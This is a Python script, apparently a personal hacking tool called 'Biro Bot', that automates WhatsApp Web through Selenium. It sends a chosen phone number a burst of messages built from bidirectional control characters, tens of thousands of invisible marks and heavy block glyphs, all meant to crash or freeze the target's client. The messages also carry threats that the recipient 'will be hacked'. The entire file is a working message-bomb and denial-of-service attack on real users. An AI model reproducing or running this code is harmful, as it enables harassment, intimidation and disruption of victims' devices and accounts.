from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from webdriver_manager.chrome import ChromeDriverManager
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from rich import print
import time
import os
import pyperclip 
import random
import io
import sys
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')
class Colors:
    GREEN = '\033[92m'
    RED = '\033[91m'
    CYAN = '\033[96m'
    YELLOW = '\033[93m'
    BOLD = '\033[1m'
    END = '\033[0m'
def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')
def show_banner():
    # Logo
    clear_screen()
    banner = f"""{Colors.RED}{Colors.BOLD}
    
    ██████╗ ██╗██████╗  ██████╗     ██████╗  ██████╗ ████████╗
    ██╔══██╗██║██╔══██╗██╔═══██╗    ██╔══██╗██╔═══██╗╚══██╔══╝
    ██████╔╝██║██████╔╝██║   ██║    ██████╔╝██║   ██║   ██║   
    ██╔══██╗██║██╔══██╗██║   ██║    ██╔══██╗██║   ██║   ██║   
    ██████╔╝██║██║  ██║╚██████╔╝    ██████╔╝╚██████╔╝   ██║   
    ╚═════╝ ╚═╝╚═╝  ╚═╝ ╚═════╝     ╚═════╝  ╚═════╝    ╚═╝   
                                {Colors.CYAN}--- VERSION 2.0 ---{Colors.RED}
                                
    {Colors.YELLOW}>> Status: Multi-Platform (Linux / Termux / Win)
    >> Engine: Selenium Ultra-Crash Protocol
    >> Dev: Marwan Elbadry{Colors.END}
    """
    print(banner)

def main():
    show_banner()
    print(f"{Colors.CYAN}✔ Loading...{Colors.END}")
    options = webdriver.ChromeOptions()
    current_dir = os.path.dirname(os.path.abspath(__file__))
    session_path = os.path.join(current_dir, "whatsapp_session")
    options.add_argument(f"user-data-dir={session_path}")
    options.add_experimental_option("excludeSwitches", ["enable-logging"])

    driver = webdriver.Chrome(service=Service(ChromeDriverManager().install()), options=options)

    driver.get("https://web.whatsapp.com")
    print("⌘ scan QR code..")
    input("✔ Press Enter to start...")
    def generate_crash_payload():
        bidi_chars = ["\u202e", "\u202d", "\u202a", "\u202c", "\u200f"]
        heavy_chars = ["▓", "▒", "░", "█", "█","▌","▌█","▧","█", "☣️", "⚠️", "🚫"]

        payload = ""
        for _ in range(2000):
            payload += random.choice(bidi_chars) + random.choice(heavy_chars)
        
        return payload
    def generate_ultra_crash():
        # (GPU/CPU) consumption
        bidi_loop = "\u202d\u202e" * 500 
        invisible_mass = "‏" * 10000
        heavy_symbols = "▓▒░█" * 200
        
        # Bomb!!
        return f"{bidi_loop}\n{heavy_symbols}\n{invisible_mass}\n{bidi_loop}"
    def send_scary_msg(phone_number, scary_text, count):
            start_time = time.time() # the time counter
            print(f"✔ The organized attack is beginning on {phone_number}...")
            url = f"https://web.whatsapp.com/send?phone={phone_number}"
            driver.get(url) 

            try:
                wait = WebDriverWait(driver, 35)

                chat_box = wait.until(EC.presence_of_element_located((By.XPATH, '//footer//div[@contenteditable="true"]')))
                
                time.sleep(3)
                

                pyperclip.copy(scary_text)

                print(f"✔ sent {count} msg...")

                for i in range(1, count + 1):
                    # dynamic_payload
                    dynamic_payload = my_msg + "\n" + generate_crash_payload()
                    # V-ATTACK
                    if i % 2 == 0:
                        final_payload = generate_ultra_crash()
                        tag = "V-ATTACK"
                    else:
                        final_payload = my_msg + "\n" + generate_crash_payload()
                        tag = "TEXT"
                    pyperclip.copy(final_payload)

                    # الإرسال
                    chat_box.send_keys(Keys.CONTROL, 'v')
                    chat_box.send_keys(Keys.ENTER)

                    # Burst Mode
                    if i % 20 == 0:
                        print(f"Done (a number of msgs is 20)")
                        time.sleep(0.1) #sleep
                    
                    # Done
                    print(f"[{i}/{count}] - Bomb! 💣")
                end_time = time.time()
                duration = round(end_time - start_time, 2)
                print(f"\n✔ mission completed during {duration}s.")
            except Exception as e:
                print(f"× Ooops Error!: {e}")

    name = input("enter name of your target (e.g. Biro) > ")
    my_msg = f"""
    ☞ {name} Contact will be hacked
    You will be hacked By Biro Bot 7 
    "أجمد تهكير في المجال"
    "★彡✦ السراب البعيد ✦彡★"
    "▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓هَهَهَهَهَهَ▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒"
    "ﭼهِازﮚﮚ بيتقْيُﮰ▒▒▒▒▒▌▌▌▌"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    "███████████████████████████"
    ███████████████████████████░░░░░░░░░░░░░░░░░░▓▓▓▓▓▓▓
    ███████████████████████████░░░░░░░░░░░░░░░░░░▓▓▓▓▓▓▓
    ███████████████████████████░░░░░░░░░░░░░░░░░░▓▓▓▓▓▓▓
    ███████████████████████████░░░░░░░░░░░░░░░░░░▓▓▓▓▓▓▓

    "♕『 بيرو المشاكس 』"
    Loading....
    """

    invisible_crash = "‏" * 50000
    
    target_number = input("enter your number phone (e.g. 01xxxxxx) > ")
    bomb_payload = (my_msg + "\n" + invisible_crash) * 10
    count = int(input("enter the count of msgs (e.g. 10) > "))
    send_scary_msg(("+2" + str(target_number)), bomb_payload, count)

    print("\n ✔ mission done successfully")
    input("Press enter to end..")
    driver.quit()

if __name__ == "__main__":
    main()
